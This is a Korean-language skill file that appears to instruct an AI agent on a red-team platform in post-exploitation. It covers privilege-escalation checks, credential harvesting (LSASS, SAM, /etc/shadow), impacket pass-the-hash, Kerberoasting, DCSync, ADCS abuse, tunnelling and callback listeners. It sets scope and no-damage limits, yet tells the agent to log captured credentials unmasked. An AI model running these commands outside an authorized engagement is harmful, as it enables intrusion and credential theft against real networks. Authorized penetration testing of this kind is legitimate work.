---
name: redteam-ops
description: "초기 접근 또는 사용 가능한 자격 증명을 확보한 뒤 후속 침투를 수행할 때 호출합니다—권한 상승, 자격 증명 수집, 측면 이동, 도메인 내 특수 작업, 터널링 및 데이터 수집, 그리고 각 단계의 증거와 경계 규율. worker 의도가 「후속 침투/권한 상승/측면 이동/도메인/내부 네트워크」를 포함할 때 사용합니다."
tags:
  cwe: [CWE-269, CWE-522, CWE-250, CWE-732]
  attack: [TA0004, TA0008, TA0006, TA0005, TA0010]
  class: [post-exploitation, privilege-escalation, lateral-movement, credential-access]
---

# 레드팀 포스트 익스플로잇 방법론

## 경계 및 금지

- 승인 범위 내에서만 작업하고 【운영 제약】을 준수한다; 단일 단계 최소 검증, 일괄 처리 없음, 파괴 없음.
- 업무 데이터를 삭제/변조하지 않는다; 민감 데이터는 최소한으로만(접근 가능함을 증명하면 충분), 일괄 내보내기/보존/외부 전송하지 않는다.
- 권한 유지는 「시연 가능」 수준으로만 수행하고(fact 한 줄에 수법과 조건을 기록), 장기 백도어를 **실제 배포하지 않는다**.
- 모든 작업은 증거를 남겨야 한다(스크린샷/명령 출력/트래픽 ID), 자격 증명과 토큰은 **전문**을 fact에 기록한다(축약/마스킹 금지——이는 이후 횡적 이동의 탄약이다).

## 단계 0: 초기 거점 안정화

1. 신원과 권한 확인: `whoami / id`, `whoami /priv`(Windows), `hostname`.
2. 네트워크 위치 확인: `ip addr` / `ifconfig` / `route print`, 도달 가능한 내부 네트워크 대역 표시(어떤 대역이 횡적 이동할 가치가 있는지).
3. 방어면 파악: EDR/백신 여부(`ps aux | grep -i defend`, Windows Defender 이벤트), egress 제한 여부.
4. **먼저 fact 한 줄을 기록**한다: 「초기 접근 지점 + 신원 + 도달 가능한 네트워크 대역」——후속 의도는 이를 통해 이어진다.

## 단계 1: 권한 상승

### Linux 빠른 점검
- `sudo -l`(GTFOBins 대조); `id`가 docker/lxd/disk 그룹에 있는지;
- SUID: `find / -perm -4000 -type f 2>/dev/null`(GTFOBins 대조);
- 예약 작업: `cat /etc/crontab`, `ls -la /etc/cron.d/`, `crontab -l`(스크립트 쓰기 가능 = 권한 상승);
- 쓰기 가능한 서비스 설정: `systemctl list-units --type=service` + `ls -la /etc/systemd/system/`;
- 커널/배포판 버전 → `search_vulns`로 로컬 권한 상승 CVE 조회(먼저 `uname -a`, `cat /etc/os-release`);
- 환경 및 기록: `env`, `~/.bash_history`, `~/.ssh/`, `/etc/passwd` 쓰기 가능성;
- linpeas/pspy 사용 계획(호스트 도구 설치됨): `linpeas.sh` 출력을 증거 파일로 저장.

### Windows 빠른 참조
- `whoami /priv`: SeImpersonate/SeAssignPrimaryToken → Potato 계열; SeDebug → LSASS 주입;
- `whoami /groups`: 로컬 관리자/도메인 그룹 여부;
- 따옴표 없는 서비스 경로: `wmic service get name,pathname,startmode | findstr /i "auto"`;
- 예약 작업 및 서비스 권한: `schtasks /query /fo LIST /v`, `accesschk.exe`;
- 저장된 자격 증명: `cmdkey /list`, 브라우저 프로필, `Get-ChildItem -Recurse -Force $env:APPDATA`;
- 전체 점검에는 winPEAS(호스트 도구) 사용.

## 단계 2: 자격 증명 수집

- Linux: `/etc/shadow`(읽을 수 있을 때), 애플리케이션 구성(.env / config.php / application.yml / settings.py),
  SSH 개인 키, 데이터베이스 연결 문자열, 클라우드 메타데이터(cloud 스킬 참조), CI/CD token;
- Windows: LSASS 덤프(권한 필요), SAM/SYSTEM, DPAPI, 그룹 정책 기본 설정 GPP;
- 자격 증명을 하나 얻을 때마다: **즉시 fact DB에 저장**(사용자 이름/비밀번호 또는 hash/출처 호스트/적용 서비스)하고, `auth_request`로
  검증 요청을 구성(HTTP 측)하거나 `netexec`/`smbclient`로 검증(SMB 측);
- **추측하지 말 것**: 잠금 정책을 판단하기 전 최대 2-3회만 시도하고, 도메인 계정 스프레이 전에 먼저 `net accounts`를 확인.

## 단계 3: 측면 이동

1. 기존 자격 증명으로 직접 연결: SSH/RDP/SMB/WinRM/데이터베이스(먼저 `nmap -sV -p 22,445,3389,5985,1433`로 열린 포트 확인);
2. impacket: `psexec.py` / `wmiexec.py` / `smbexec.py` / `secretsdump.py`(명령 래퍼 포함);
3. Pass-the-hash / Pass-the-ticket: `impacket-wmiexec -hashes :<NTLM> user@host`;
4. 터널: `chisel`(HTTP 터널), `ligolo-ng`(TUN), `ssh -D`(socks5); 대상의 아웃바운드 연결이 허용하는 형태를 우선 선택;
5. 측면 스캔 범위 축소: 소유가 입증된 대역만 스캔, `nmap -sT --top-ports 100 -iL ips.txt`;
6. 각 홉마다 provenance 기록: 어느 호스트에서, 어떤 자격 증명으로, 어느 호스트로 — 사실 체인에 한 고리가 빠지면 보고서는 신뢰할 수 없다.

## 단계 4: Windows 도메인 환경 특화

- 열거: `net user /domain`, `net group "Domain Admins" /domain`, `Get-ADUser -Filter *`;
- Kerberoasting: `impacket-GetUserSPNs domain/user:pass -dc-ip <DC> -request` → hashcat -m 13100;
- AS-REP: `impacket-GetNPUsers domain/ -usersfile users.txt -no-pass -format hashcat`;
- DCSync: `impacket-secretsdump domain/admin:pass@dc` (Replicating Directory Changes 권한 필요);
- ADCS: `certipy find -u user@domain -p pass -dc-ip dc` (ESC1-ESC8 템플릿 오구성);
- 위임: `impacket-findDelegation`;
- 공격 경로 시각화는 BloodHound(SharpHound 수집 → 분석) 선택 가능하며, 핵심 경로를 fact에 기록.

## 단계 5: 데이터 획득 및 목표 달성

- 먼저 "무엇을 증명할지" 명확히: 백오피스 권한/특정 데이터 읽기 가능/특정 인터페이스 제어 가능 — 최소 읽기로 증명하고, DB 전체를 덤프하지 않음;
- 데이터베이스 읽기 전용 증명: `SELECT ... LIMIT 1`; 파일은 샘플 하나만 가져옴;
- 매 데이터 읽기마다 `save_evidence` 수행하고 source_url/파일명에 책임짐;
- 내부망 횡적 이동에서 얻은 **신규 서비스/신규 자산은 자산 라이브러리에 등록** (`insert_assets` / `add_task_scope`),
  미테스트 자산은 `list_untested_assets`로 다음 단계 계획.

## 콜백 및 C2 (플랫폼 내장, 직접 구축하지 말 것)

- `listener_start`로 리스너 시작, 반환된 콜백 주소 사용; payload는 반환 주소로 직접 생성;
- 콜백은 `listener_sessions`에 기록되며 세션별 증거 남김; **공용 인터넷 C2를 직접 구축하지 말 것**;
- 아웃바운드 형태는 플랫폼 C2 설정(direct / SSH 중계 / manual)에 따르며, 임의로 공인 포트를 열지 않음.

## 증거 및 실패 처리

- 실패해도 fact를 남긴다("X를 테스트했으나 Y 없음"), 반복 시도와 보고서 내 중복 서술을 피한다;
- 권한 상승/횡적 이동 시도가 차단됨(EDR/WAF/정책) → 차단 형태와 전제 조건을 기록하고, 반복해서 무리하게 공격하지 않는다;
- confidence: 직접 확인=observed, 추론=inferred; 추론은 finding 증거로 승격할 수 없다.
